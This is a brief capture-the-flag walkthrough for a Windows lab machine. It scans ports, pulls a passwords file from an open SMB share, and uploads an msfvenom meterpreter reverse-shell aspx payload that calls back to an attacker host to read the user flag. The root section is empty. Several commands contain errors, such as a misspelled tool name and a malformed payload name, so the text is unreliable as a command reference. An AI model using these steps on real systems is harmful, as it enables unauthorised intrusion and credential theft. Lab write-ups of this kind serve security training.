# Pre-Engagement Briefing
## User Flag
First you should scan the ports of the attacked server by running `nmap -A -p- IP`. You will see that the smb-ports are open. To check the smb-shares run `smb-client -L \\\\IP`. You will see some standard-shares and a share called nt4wrksv to check the share run `smb-client \\\\IP\\nt4wrksv`. In the smb-environment use `ls` to see the content and then use `get passwords.txt` to download the file. 

Create a reverse-shell by running `msfvenom -p windows/x64/meterpreter/-reverse_tcp LHOST=IP LPORT=PORT -f aspx -o shell.aspx. After you created the shell you can upload the shell by using smb-client and `put shell.aspx`. You can start the uploaded shell by accessing it in your browser by navigating to "IP:49663/nt4wrksv/shell.aspx". After the shell is established run `cat /Users/Bob/Desktop/user.txt` to get the flag.

## Root Flag


